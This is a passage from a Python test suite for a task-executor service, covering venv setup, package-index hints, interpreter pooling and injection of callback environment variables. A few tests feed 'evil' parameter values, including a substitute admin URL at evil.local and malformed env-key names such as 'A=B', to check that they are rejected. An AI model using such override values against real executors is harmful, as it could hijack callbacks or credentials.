        return FakeProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    venv_dir = tmp_path / '.venvs' / 'task-extra'
    asyncio.run(execute_module.ensure_venv(venv_dir, ['requests>=2']))

    assert len(calls) == 2
    pip_args = list(calls[1])
    assert pip_args[pip_args.index('--index-url') + 1] == 'https://registry.example/simple/'
    extra_idx = pip_args.index('--extra-index-url')
    assert extra_idx > pip_args.index('--index-url')
    assert pip_args[extra_idx + 1] == 'https://pypi.example.org/simple/'


def test_ensure_venv_omits_extra_index_when_unset(monkeypatch, tmp_path):
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'pypi_registry_url', 'https://registry.example/simple/')
    monkeypatch.setattr(execute_module.settings, 'pypi_extra_index_url', '')

    class FakeProc:
        returncode = 0

        async def communicate(self):
            return b'', b''

        def kill(self):
            pass

        async def wait(self):
            return 0

    calls = []

    async def fake_exec(*args, **kwargs):
        calls.append(args)
        return FakeProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    asyncio.run(execute_module.ensure_venv(tmp_path / '.venvs' / 'task-noextra', ['requests>=2']))

    pip_args = list(calls[1])
    assert '--extra-index-url' not in pip_args


def test_pypi_index_hint_branches():
    from routers.execute import _pypi_index_hint

    # 无任何索引配置 → 空提示（uv 走默认 PyPI）
    assert _pypi_index_hint('', '') == ''
    # 仅附加索引（无私有源）→ 不出现"无上游"措辞
    hint_extra_only = _pypi_index_hint('', 'https://pypi.example.org/simple/')
    assert 'index-url=https://pypi.org/simple' in hint_extra_only
    assert '无上游' not in hint_extra_only
    # 仅私有源 → 提示"替换默认索引、无上游"与处置动作
    hint_private = _pypi_index_hint('https://registry.example/simple/')
    assert 'index-url=https://registry.example/simple/' in hint_private
    assert '无上游' in hint_private
    assert 'PYPI_EXTRA_INDEX_URL' in hint_private


def test_ensure_venv_failure_message_carries_index_hint(monkeypatch, tmp_path):
    """uv pip install 失败时, 报错必须带上实际 --index-url 与私有源无上游提示。"""
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'pypi_registry_url', 'https://registry.example/simple/')
    monkeypatch.setattr(execute_module.settings, 'pypi_extra_index_url', '')

    class FakeProc:
        def __init__(self, returncode):
            self.returncode = returncode

        async def communicate(self):
            return b'no matching distribution', b''

        def kill(self):
            pass

        async def wait(self):
            return 0

    async def fake_exec(*args, **kwargs):
        # venv 阶段成功、pip install 阶段失败——隔离出 pip 的报错路径。
        if 'venv' in list(args):
            return FakeProc(0)
        return FakeProc(1)

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    with pytest.raises(RuntimeError) as exc:
        asyncio.run(execute_module.ensure_venv(tmp_path / '.venvs' / 'task-hint', ['no-such-pkg']))
    assert 'uv pip install 执行失败' in str(exc.value)
    assert 'index-url=https://registry.example/simple/' in str(exc.value)
    assert '无上游' in str(exc.value)


# ---------------------------------------------------------------------------
# R4-C P2: uv / venv hardening
# ---------------------------------------------------------------------------

class _FakeUvProc:
    def __init__(self, venv_dir, returncode=0, output=b'', hang=False):
        self.venv_dir = venv_dir
        self.returncode = returncode
        self._output = output
        self._hang = hang
        self.killed = False
        # P3: 超时收尾升级为 _kill_process_tree——它要求进程句柄带 pid。
        # 取超出任何真实 pid_max 的值：POSIX 上 os.getpgid 必抛
        # ProcessLookupError（绝无误杀无关进程组的风险），回退到
        # proc.kill()（正是本断言追踪的调用）；win32 上 taskkill 走被
        # monkeypatch 的 fake_exec（返回本假件），随后同样落到 proc.kill()。
        self.pid = 999_999_999

    async def communicate(self):
        # simulate uv creating a half-built venv before (possibly) hanging
        self.venv_dir.mkdir(parents=True, exist_ok=True)
        if self._hang:
            await asyncio.sleep(999)
        return (self._output, b'')

    def kill(self):
        self.killed = True

    async def wait(self):
        return 0


def test_ensure_venv_timeout_kills_uv_and_removes_half_built_venv(tmp_path, monkeypatch):
    """P2: on `uv venv` timeout the uv process must be killed and the
    half-built venv removed so the next run cannot silently reuse it."""
    from routers import execute as execute_module

    venv_dir = tmp_path / '.venvs' / 'taskA'
    proc = _FakeUvProc(venv_dir, hang=True)

    async def fake_exec(*args, **kwargs):
        return proc

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    monkeypatch.setattr(execute_module, 'UV_VENV_TIMEOUT_SECONDS', 0.05)

    with pytest.raises(RuntimeError, match='uv venv 超时'):
        asyncio.run(execute_module.ensure_venv(venv_dir, []))
    assert proc.killed
    assert not venv_dir.exists()


def test_ensure_venv_creation_failure_removes_venv_dir(tmp_path, monkeypatch):
    from routers import execute as execute_module

    venv_dir = tmp_path / '.venvs' / 'taskA2'
    proc = _FakeUvProc(venv_dir, returncode=1, output=b'boom')

    async def fake_exec(*args, **kwargs):
        return proc

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    monkeypatch.setattr(execute_module, 'UV_VENV_TIMEOUT_SECONDS', 5)

    with pytest.raises(RuntimeError, match='uv venv 执行失败'):
        asyncio.run(execute_module.ensure_venv(venv_dir, []))
    assert not venv_dir.exists()


def test_ensure_venv_registers_pool_interpreter_during_creation_and_releases_after(tmp_path, monkeypatch):
    """NETOPT-6②：`uv venv` 期间池解释器必须登记在册（此刻 venv 尚无
    pyvenv.cfg，venv 依赖扫描覆盖不了这个窗口），ensure_venv 返回后解除
    （此后由 pyvenv.cfg home 接管第一道否决权）。"""
    from routers import execute as execute_module

    pool_python = tmp_path / 'pool' / 'cpython-3.9.20-x' / 'python.exe'
    pool_python.parent.mkdir(parents=True)
    pool_python.write_bytes(b'')

    async def fake_ensure_interpreter(version, timeout):
        return pool_python

    monkeypatch.setattr(execute_module, '_ensure_interpreter', fake_ensure_interpreter)

    during = []

    class FakeProc:
        returncode = 0

        async def communicate(self):
            return b'', b''

        def kill(self):
            pass

        async def wait(self):
            return 0

    async def fake_exec(*args, **kwargs):
        during.append(execute_module.list_live_pool_interpreter_paths())
        return FakeProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    monkeypatch.setattr(execute_module.settings, 'pypi_registry_url', '')

    execute_module._live_pool_interpreters.clear()
    try:
        asyncio.run(execute_module.ensure_venv(
            tmp_path / '.venvs' / 'task-live', [], python_version='3.9'))
    finally:
        execute_module._live_pool_interpreters.clear()

    assert during and during[0] == [str(pool_python)], (
        f'`uv venv` 运行期间池解释器必须已登记，实际 {during}'
    )
    assert execute_module.list_live_pool_interpreter_paths() == [], (
        'ensure_venv 返回后登记必须解除'
    )


def test_ensure_venv_failure_releases_pool_interpreter_registration(tmp_path, monkeypatch):
    """NETOPT-6② 反证：`uv venv` 失败路径同样必须解除登记（防 liveness 泄漏
    把该池版本永久 pin 死）。"""
    from routers import execute as execute_module

    pool_python = tmp_path / 'pool' / 'cpython-3.9.20-x' / 'python.exe'
    pool_python.parent.mkdir(parents=True)
    pool_python.write_bytes(b'')

    async def fake_ensure_interpreter(version, timeout):
        return pool_python

    monkeypatch.setattr(execute_module, '_ensure_interpreter', fake_ensure_interpreter)
    monkeypatch.setattr(execute_module, 'UV_VENV_TIMEOUT_SECONDS', 5)
    monkeypatch.setattr(execute_module.settings, 'pypi_registry_url', '')

    async def fake_exec(*args, **kwargs):
        return _FakeUvProc(tmp_path / '.venvs' / 'task-dead', returncode=1, output=b'boom')

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)

    execute_module._live_pool_interpreters.clear()
    try:
        with pytest.raises(RuntimeError, match='uv venv 执行失败'):
            asyncio.run(execute_module.ensure_venv(
                tmp_path / '.venvs' / 'task-dead', [], python_version='3.9'))
    finally:
        execute_module._live_pool_interpreters.clear()

    assert execute_module.list_live_pool_interpreter_paths() == [], (
        '失败路径也必须解除登记'
    )


def _make_reusable_venv(venv_dir, version_info='3.12.13'):
    """Create a venv dir that passes ensure_venv's reuse validation.

    FR-16 follow-up (WS4): ensure_venv now validates a cached venv before
    reusing it (a venv whose backing pool interpreter was reclaimed is a dead
    shim — reusing it fails at exec time with a confusing exit code). An empty
    directory is therefore no longer a stand-in for "venv exists": it is
    correctly detected as stale and rebuilt. Tests that want the REUSE path
    (skip `uv venv`, go straight to `uv pip install`) must create a venv that
    looks alive — pyvenv.cfg with a `home` that still exists, plus the python
    binary.
    """
    if sys.platform == 'win32':
        python_bin = venv_dir / 'Scripts' / 'python.exe'
    else:
        python_bin = venv_dir / 'bin' / 'python'
    python_bin.parent.mkdir(parents=True, exist_ok=True)
    python_bin.write_bytes(b'')
    venv_dir.mkdir(parents=True, exist_ok=True)
    (venv_dir / 'pyvenv.cfg').write_text(
        f'home = {venv_dir}\nimplementation = CPython\n'
        f'uv = 0.8.17\nversion_info = {version_info}\n'
        'include-system-site-packages = false\n',
        encoding='utf-8',
    )
    return venv_dir


def test_ensure_venv_reuse_refreshes_venv_dir_mtime(tmp_path, monkeypatch):
    """2026-10-31：命中已缓存的 venv 时必须**续期目录 mtime**。

    背景：`.venvs/<name>` 的回收只看目录 mtime（maintenance 的分片 TTL 清扫，
    默认 7 天）。两个写面在"纯复用"时都不刷新它——`uv venv` 命中已存在环境
    只打 hint 后退出、不改 mtime；`uv pip install` 会刷新但只有 requirements
    非空才跑。于是"只声明版本、无依赖"的任务每 7 天必被删一次并重建（若解释器
    池同期被 LRU 回收还要重下 250MB）。修复＝命中即 os.utime 续期，与
    pkg_cache 的 LRU 续期同款，也与 executor-node 逐条对等。
    """
    from routers import execute as execute_module

    venv_dir = _make_reusable_venv(tmp_path / '.venvs' / 'taskTouch')
    # 把 mtime 退到 30 天前：续期后必须回到"现在"附近。
    stale = time.time() - 30 * 24 * 3600
    os.utime(venv_dir, (stale, stale))
    assert os.stat(venv_dir).st_mtime < time.time() - 29 * 24 * 3600

    proc = _FakeUvProc(venv_dir, returncode=0)

    async def fake_exec(*args, **kwargs):
        return proc

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    monkeypatch.setattr(execute_module, 'UV_VENV_TIMEOUT_SECONDS', 5)

    asyncio.run(execute_module.ensure_venv(venv_dir, []))
    refreshed = os.stat(venv_dir).st_mtime
    assert refreshed > time.time() - 3600, (
        '复用命中必须续期 venv 目录 mtime，否则 TTL 清扫会把它当过期删掉'
    )


def test_ensure_venv_rebuild_does_not_call_utime(tmp_path, monkeypatch):
    """负向对照：**重建**分支不得调用 os.utime。

    续期只属于命中路径。若重建也调 utime，排障时无法再从 mtime 区分
    "复用了" 与 "重建了"（两者都不改 mtime 之外，重建本身就会刷新它）。
    """
    from routers import execute as execute_module

    # 版本不符 → _venv_reuse_problem 必然返回问题 → 走重建。
    venv_dir = _make_reusable_venv(
        tmp_path / '.venvs' / 'taskNoTouch', version_info='3.9.25'
    )

    touched: list[str] = []
    real_utime = os.utime

    def spy_utime(path, *args, **kwargs):
        touched.append(str(path))
        return real_utime(path, *args, **kwargs)

    monkeypatch.setattr(execute_module.os, 'utime', spy_utime)

    proc = _FakeUvProc(venv_dir, returncode=0)

    async def fake_exec(*args, **kwargs):
        return proc

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    monkeypatch.setattr(execute_module, 'UV_VENV_TIMEOUT_SECONDS', 5)
    # 声明版本 → 会去池里取解释器；替身化，避免真 spawn uv。
    async def fake_ensure_interpreter(version, timeout):
        return tmp_path / 'pool' / 'cpython-3.12.13-x' / 'python'

    monkeypatch.setattr(
        execute_module, '_ensure_interpreter', fake_ensure_interpreter
    )
    monkeypatch.setattr(execute_module.settings, 'pypi_registry_url', '')

    execute_module._live_pool_interpreters.clear()
    try:
        asyncio.run(execute_module.ensure_venv(venv_dir, [], python_version='3.12'))
    finally:
        execute_module._live_pool_interpreters.clear()

    assert str(venv_dir) not in touched, (
        '重建路径不应续期 mtime——续期是命中路径的语义'
    )


def test_ensure_venv_install_failure_message_truncated(tmp_path, monkeypatch):
    """P2: full uv output must not flow untruncated into errorMessage
    (admin DTO MaxLength 4096)."""
    from routers import execute as execute_module

    # A REUSABLE venv -> straight to pip install (the path under test).
    venv_dir = _make_reusable_venv(tmp_path / '.venvs' / 'taskB')
    proc = _FakeUvProc(venv_dir, returncode=1, output=b'x' * 20000)

    async def fake_exec(*args, **kwargs):
        return proc

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)
    monkeypatch.setattr(execute_module, 'UV_PIP_TIMEOUT_SECONDS', 5)

    with pytest.raises(RuntimeError) as exc:
        asyncio.run(execute_module.ensure_venv(venv_dir, ['requests>=2']))
    message = str(exc.value)
    # DEEP-AUDIT B·2.2 后消息可能带 `（index-url=...; ...）` 索引提示段，
    # 只断言前缀与截断契约本身，不锁提示段有无。
    assert message.startswith('uv pip install 执行失败')
    assert len(message) <= 4100
    assert 'truncated' in message


# ---------------------------------------------------------------------------
# R4-C P3: node runtime + requirements is not silent anymore
# ---------------------------------------------------------------------------

def test_node_runtime_with_requirements_logs_warning(tmp_path, monkeypatch, caplog):
    """P3-18（执行器服务审计 2026-10-26）：node 依赖在本侧从「warn 后照跑，
    运行期 MODULE_NOT_FOUND」改为 prepare 期**显式失败**（旧文案
    'runtime=node ignores requirements' 已随行为一起退役）。本用例由
    "只记日志" 升级为 "warn + 快速失败"，失败文案命中 runtime_missing 分类。"""
    import logging
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))

    async def fail_spawn(*args, **kwargs):
        raise RuntimeError('no subprocess in test')

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fail_spawn)

    req = ExecuteRequest(
        executionId='exec-nodereq',
        task={'runtime': 'node', 'entrypoint': 'main.js', 'requirements': ['left-pad']},
    )
    with caplog.at_level(logging.WARNING, logger='routers.execute'):
        result = asyncio.run(run_task(req))
    assert result['success'] is False
    # prepare 期拒绝，绝不进入 spawn（fail_spawn 若被调用，run_task 会走
    # "意外异常" 分支而不是本分类文案）。
    assert '不支持 runtime=node 的依赖安装' in (result.get('errorMessage') or '')
    assert 'runtime "node" 不可用' in (result.get('errorMessage') or '')
    # warn 面仍保留（运维可见），且文案携带新语义
    assert 'runtime=node with requirements' in caplog.text


# ---------------------------------------------------------------------------
# N33 (round-9): per-execution callback env injection (executor-node parity)
# ---------------------------------------------------------------------------

class _FakeLineStream:
    def __init__(self, lines):
        self._lines = lines

    def __aiter__(self):
        async def _gen():
            for line in self._lines:
                yield line
        return _gen()


class _FakeTaskProc:
    def __init__(self):
        self.returncode = 0
        self.stdout = _FakeLineStream([b'ok\n'])
        self.pid = 4242

    async def wait(self):
        return 0


def _run_task_capture_env(tmp_path, monkeypatch, *, params=None, exec_id='exec-cbenv', shared_token='test-secret-vector'):
    """Run run_task with a mocked spawn and return the child env dict."""
    import auth as auth_module
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'admin_api_url', 'http://admin.local')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', '')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', '')
    monkeypatch.setattr(execute_module.settings, 'executor_address', 'localhost:8001')
    monkeypatch.setattr(execute_module.settings, 'executor_address_public', 'pub:9000')
    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', shared_token)
    monkeypatch.setattr(execute_module.settings, 'executor_secret', '')
    monkeypatch.delenv('EXECUTION_CALLBACK_SECRET', raising=False)
    monkeypatch.setattr(auth_module, '_executor_token_hash', None)

    captured = {}

    async def fake_spawn(*args, **kwargs):
        captured['env'] = dict(kwargs.get('env') or {})
        return _FakeTaskProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_spawn)

    req = ExecuteRequest(
        executionId=exec_id,
        task={'name': 'cb', 'runtime': 'python', 'entrypoint': 'main.py', 'timeoutSeconds': 30},
        params=params,
    )
    result = asyncio.run(run_task(req))
    assert result['success'] is True
    return captured['env']


def test_run_task_injects_callback_env_triple(tmp_path, monkeypatch):
    """N33: task children get AUTOFLOW_CALLBACK_TOKEN (v1 HMAC bound to the
    executionId, TTL = timeout + 900s grace) plus the admin URL and the
    registered executor address — the three vars autoflow-sdk ctx.callback
    needs; previously python executors left ctx.callback permanently disabled."""
    import time
    from execution_callback_token import _compute_signature

    env = _run_task_capture_env(tmp_path, monkeypatch)

    token = env['AUTOFLOW_CALLBACK_TOKEN']
    parts = token.split('.')
    assert parts[0] == 'v1'
    assert parts[1] == 'exec-cbenv'
    now = int(time.time())
    # 全量套件在高负载下 _run_task_capture_env 到断言可能跨越数秒（曾实测 6s
    # 令 ±5s 边界假红）；TTL 930s 保持不变，放宽容差到 ±30s 仍足以抓住 TTL 漂移。
    assert now + 30 + 900 - 30 <= int(parts[2]) <= now + 30 + 900 + 30
    assert parts[3] == _compute_signature('test-secret-vector', '.'.join(parts[:3]))

    assert env['AUTOFLOW_ADMIN_API_URL'] == 'http://admin.local'
    assert env['AUTOFLOW_EXECUTOR_ADDRESS'] == 'pub:9000'


def test_run_task_injects_device_fingerprint_env_for_sdk_callbacks(tmp_path, monkeypatch):
    """ADR-017 阶段 3（协议 v6）：任务子进程拿到 AUTOFLOW_DEVICE_FINGERPRINT。

    为什么这条是**必需**的（而不只是「本执行器自己回调的镜像」）：本执行器
    五处终态回调由 `_executor_callback_identity()` 盖章，但任务代码经
    autoflow-sdk `ctx.callback` / `report_success` 发起的回调走的是**另一条**
    出站路径——SDK 从 env 读凭据（`_CALLBACK_ENV_KEYS`）自己拼载荷。没有本注入，
    那条路径在「共享令牌 + 同址碰撞」下无法被 admin 归到正确的执行器行。

    反证有牙：删掉 `env['AUTOFLOW_DEVICE_FINGERPRINT'] = fingerprint` 注入，
    本用例即红。
    """
    from routers import execute as execute_module

    monkeypatch.setattr(
        execute_module, 'get_device_fingerprint', lambda: _FINGERPRINT)
    env = _run_task_capture_env(tmp_path, monkeypatch)

    assert env['AUTOFLOW_DEVICE_FINGERPRINT'] == _FINGERPRINT


def test_run_task_omits_device_fingerprint_env_when_collection_fails(tmp_path, monkeypatch):
    """采集失败 → 该 env 键**整个缺席**（不是空串）。

    与回调体的纪律逐字一致（value 侧同款：SDK 拿到空串会把它当「已知」并盖上
    一个空指纹，而 admin 会读成「v6 执行器上报了空指纹」）。register/heartbeat/
    回调体/env 四处必须是同一条规则，缺一处就是一条静默丢行身份的通道。
    """
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module, 'get_device_fingerprint', lambda: None)
    env = _run_task_capture_env(tmp_path, monkeypatch)

    assert 'AUTOFLOW_DEVICE_FINGERPRINT' not in env


def test_run_task_callback_env_not_overridable_by_params(tmp_path, monkeypatch):
    """Injection happens after the params loop — user params can never
    shadow the callback credentials (node N23 parity)."""
    env = _run_task_capture_env(tmp_path, monkeypatch, params={
        'callback_token': 'evil',
        'admin_api_url': 'http://evil.local',
        'executor_address': 'evil:1',
    })
    assert env['AUTOFLOW_CALLBACK_TOKEN'].startswith('v1.exec-cbenv.')
    assert env['AUTOFLOW_ADMIN_API_URL'] == 'http://admin.local'
    assert env['AUTOFLOW_EXECUTOR_ADDRESS'] == 'pub:9000'


def test_run_task_params_key_gate_skips_illegal_keys_and_warns(tmp_path, monkeypatch, caplog):
    """P2-2（2026-10-26 执行器域审计）：params 逐键通道的键名闸。

    非法键（含 =/空格/短横线/点/空串/unicode/超 64 字符）跳过并留一条 warn，
    合法键照常注入——绝不让一个手滑键名弄挂整次执行。此前零校验：含 = 的键
    落到 env[f'AUTOFLOW_{k.upper()}'] 会产出坏 env 名（node 侧 spawn 构造 env
    直接抛错，secrets 向量 illegal-equals 同形），两端失败方式还不一致。

    规则 SSOT：protocol.json 顶层 params 段（keyPattern [A-Za-z0-9_]{1,64}）。
    三端同款（常量注释互指）：admin dispatch-params-keys.util.ts（源头主闸）、
    node param-env.ts isInjectableParamEnvKey；向量对账在
    test_executor_protocol_contract.py 的 params 段。
    """
    import logging
    boundary_ok = 'a' * 64
    too_long = 'b' * 65

    with caplog.at_level(logging.WARNING, logger='routers.execute'):
        env = _run_task_capture_env(tmp_path, monkeypatch, params={
            'LIMIT': '3',
            'region': 'eu',
            boundary_ok: 'ok',
            'A=B': 'evil',
            'MY-KEY': 'evil',
            'MY SPACE': 'evil',
            '': 'evil',
            'bad.dot': 'evil',
            '区域': 'evil',
            too_long: 'evil',
        })

    # 合法键（含数字前缀形态、64 上界）照常注入
    assert env['AUTOFLOW_LIMIT'] == '3'
    assert env['AUTOFLOW_REGION'] == 'eu'
    assert env[f'AUTOFLOW_{boundary_ok.upper()}'] == 'ok'
    # 非法键全部缺席（= / 空格 / 短横线 / 点 / 空键 / unicode / 越界长度）
    assert 'AUTOFLOW_A=B' not in env
    assert 'AUTOFLOW_MY-KEY' not in env
    assert 'AUTOFLOW_MY SPACE' not in env
    assert 'AUTOFLOW_' not in env or env.get('AUTOFLOW_') != 'evil'
    assert 'AUTOFLOW_BAD.DOT' not in env
    assert 'AUTOFLOW_区域' not in env
    assert f'AUTOFLOW_{too_long.upper()}' not in env

    gate_warns = [r for r in caplog.records if 'Ignored' in r.getMessage()
                  and 'task param' in r.getMessage()]
    assert len(gate_warns) == 1
    assert 'A=B' in gate_warns[0].getMessage()


def test_injected_env_round_trips_into_the_sdk_callback_row_identity(tmp_path, monkeypatch):
    """端到端：执行器产出的 env → 真实 SDK TaskContext → 回调载荷带行身份。

    与 test_audit_fixes.py 的 A-11R 跨模块用例同款理由（以及同款「SDK 未安装则
    跳过」的诚实处理）：执行器注入 env 与 SDK 读取 env 是**两处独立实现**，各自
    的单测可以同时全绿而线缆契约是错的——本用例把两侧钉在一起，证明「任务代码
    经 ctx.callback 发起的回调」确实带上了 deviceFingerprint（这是执行器自己五处
    手拼 dict 之外的**第二条**出站路径，本任务要求的正是每条出站回调都带行身份）。

    反证有牙：删掉 `_build_child_env` 之前的 AUTOFLOW_DEVICE_FINGERPRINT 注入，
    SDK 侧 device_fingerprint 即为 None → client.device_fingerprint 为空 → 本用例红。
    """
    sdk_context = pytest.importorskip(
        'autoflow_sdk.context',
        reason='autoflow-sdk 未安装：跨模块契约无从验证（非失败）',
    )
    from routers import execute as execute_module

    monkeypatch.setattr(
        execute_module, 'get_device_fingerprint', lambda: _FINGERPRINT)
    env = _run_task_capture_env(tmp_path, monkeypatch)

    saved = dict(os.environ)
    try:
        os.environ.update({k: v for k, v in env.items() if isinstance(v, str)})
        ctx = sdk_context.TaskContext.from_env()
    finally:
        os.environ.clear()
        os.environ.update(saved)

    assert ctx.device_fingerprint == _FINGERPRINT
    # SDK 把行身份透传进真正的出站客户端（同址多行并存时 admin 据此归行）
    assert ctx.callback.device_fingerprint == _FINGERPRINT
    # 平台管道不得泄漏进用户参数视图（与 executor_address 同款纪律）
    assert 'device_fingerprint' not in ctx.params


def test_run_task_runtime_version_resolves_interpreter_and_runs_with_it(monkeypatch, tmp_path, real_cmd):
    """E-1（审计补漏）：声明 runtimeVersion 的任务全链集成守卫——"版本声明 →
    解释器解析（ensure_version 接线）→ 用解析出的解释器执行"。

    背景：test_interpreters.py 覆盖了 ensure_version/resolve_python_bin 的单元
    行为，test_execute.py 覆盖了 execute 路由，但此前没有任何用例验证"带
    runtimeVersion: '3.9' 的请求到达后，run_task 会以该版本调用解释器解析，
    并把返回的池内解释器用于执行"（executor-node 有
    execute.python-multiversion.spec.ts 对等，python 侧无）。D14 的核心承诺
    ——"声明版本取不到就失败，绝不静默回退宿主解释器"——的接线回归没有守卫。

    本用例走 **AC-04c 无依赖分支**：无 requirements、无 glue，声明版本后
    run_task 必须调 `_ensure_interpreter('3.9')` 并把返回路径放进命令 argv。
    """
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'admin_api_url', 'http://admin.local')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', '')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', '')
    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', 'tok')
    monkeypatch.setattr(execute_module.settings, 'executor_secret', '')

    pool_python = tmp_path / 'pool' / 'cpython-3.9.25-windows-x86_64-none' / 'python.exe'
    pool_python.parent.mkdir(parents=True)
    pool_python.write_bytes(b'')

    resolved = []

    async def fake_ensure_interpreter(version, timeout):
        resolved.append((version, timeout))
        return pool_python

    monkeypatch.setattr(execute_module, '_ensure_interpreter', fake_ensure_interpreter)

    spawns = []

    async def fake_spawn(*args, **kwargs):
        spawns.append(list(args))
        return _FakeTaskProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_spawn)

    req = ExecuteRequest(executionId='exec-rtv', task={
        'id': 'task-rtv', 'runtime': 'python', 'script': 'print(1)',
        'runtimeVersion': '3.9',
    })
    result = asyncio.run(run_task(req))

    assert result['success'] is True
    # ① 声明版本必须交给解释器解析（以正确版本 + 受控超时预算）
    assert resolved == [('3.9', execute_module._interpreter_download_timeout())], (
        f'run_task 必须按声明版本调 _ensure_interpreter，实际 {resolved}'
    )
    # ② 解析出的池内解释器必须真正用于执行（argv[0] 是被解析路径，不是宿主 python）
    assert spawns, '任务必须真正 spawn 子进程'
    # EXEC-02：真实命令在 launcher 包装的 `--` 之后（argv 外层是解释器 + 脚本）
    task_argv = real_cmd(spawns[0])
    assert task_argv[0] == str(pool_python), (
        f'无依赖分支必须用解析出的解释器执行，实际 argv[0]={task_argv[0]!r}'
    )


def test_run_task_registers_pool_interpreter_liveness_during_the_run(monkeypatch, tmp_path):
    """NETOPT-6②：AC-04c 无依赖分支运行期间，解析出的池解释器必须登记进
    liveness 集合（maintenance 池回收的否决权数据源），run_task 结束后注销。

    反证场景：glue（AC-11a）/无依赖 python（AC-04c）不建 venv，pyvenv.cfg
    依赖扫描覆盖不了——不登记的话，6h/紧急 LRU 回收会在任务运行中途 rmtree
    掉解释器目录断火，且活跃版本（mtime 最老）最优先被回收。"""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'admin_api_url', 'http://admin.local')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', '')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', '')
    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', 'tok')
    monkeypatch.setattr(execute_module.settings, 'executor_secret', '')

    pool_python = tmp_path / 'pool' / 'cpython-3.9.25-windows-x86_64-none' / 'python.exe'
    pool_python.parent.mkdir(parents=True)
    pool_python.write_bytes(b'')

    async def fake_ensure_interpreter(version, timeout):
        return pool_python

    monkeypatch.setattr(execute_module, '_ensure_interpreter', fake_ensure_interpreter)

    during_run = []

    async def fake_spawn(*args, **kwargs):
        # spawn 时刻 = 解释器已解析、进程即将运行：liveness 必须已登记
        during_run.append(execute_module.list_live_pool_interpreter_paths())
        return _FakeTaskProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_spawn)

    execute_module._live_pool_interpreters.clear()
    try:
        req = ExecuteRequest(executionId='exec-live-pool', task={
            'id': 'task-live-pool', 'runtime': 'python', 'script': 'print(1)',
            'runtimeVersion': '3.9',
        })
        result = asyncio.run(run_task(req))
    finally:
        execute_module._live_pool_interpreters.clear()

    assert result['success'] is True
    assert during_run == [[str(pool_python)]], (
        f'运行中（spawn 时刻）池解释器必须已登记进 liveness 集合，实际 {during_run}'
    )
    # run_task 返回 = 进程结束：登记必须解除，否则该池版本此后永远无法回收
    assert execute_module.list_live_pool_interpreter_paths() == []


def test_run_task_runtime_version_unavailable_fails_loudly(monkeypatch, tmp_path):
    """E-1 反证：声明版本取不到 → 明确失败为 interpreter_unavailable，
    绝不静默回退宿主解释器（D14）。"""
    import interpreters
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    monkeypatch.setattr(execute_module.settings, 'admin_api_url', 'http://admin.local')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', '')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', '')
    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', 'tok')
    monkeypatch.setattr(execute_module.settings, 'executor_secret', '')

    spawns = []

    async def fake_spawn(*args, **kwargs):
        spawns.append(list(args))
        return _FakeTaskProc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_spawn)

    async def boom(version, timeout):
        raise interpreters.InterpreterUnavailable('3.9', 'download_failed', 'simulated')

    monkeypatch.setattr(execute_module, '_ensure_interpreter', boom)

    req = ExecuteRequest(executionId='exec-rtv-fail', task={
        'id': 'task-rtv-fail', 'runtime': 'python', 'script': 'print(1)',
        'runtimeVersion': '3.9',
    })
    result = asyncio.run(run_task(req))

    assert result['success'] is False
    assert spawns == [], '取不到声明版本时绝不能 spawn 任何进程（不静默回退）'
    assert 'interpreter' in (result.get('errorMessage') or '').lower() or \
        '3.9' in (result.get('errorMessage') or '')


def test_run_task_omits_callback_token_without_secret(tmp_path, monkeypatch):
    """Dev executor with no token configured: AUTOFLOW_CALLBACK_TOKEN is
    simply omitted (SDK stays disabled) instead of minting a bogus token;
    the non-secret routing vars are still injected."""
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'executor_secret', '')
    monkeypatch.delenv('EXECUTOR_SHARED_TOKEN', raising=False)
    monkeypatch.delenv('EXECUTOR_SECRET', raising=False)

    env = _run_task_capture_env(
        tmp_path, monkeypatch, exec_id='exec-nosecret', shared_token=''
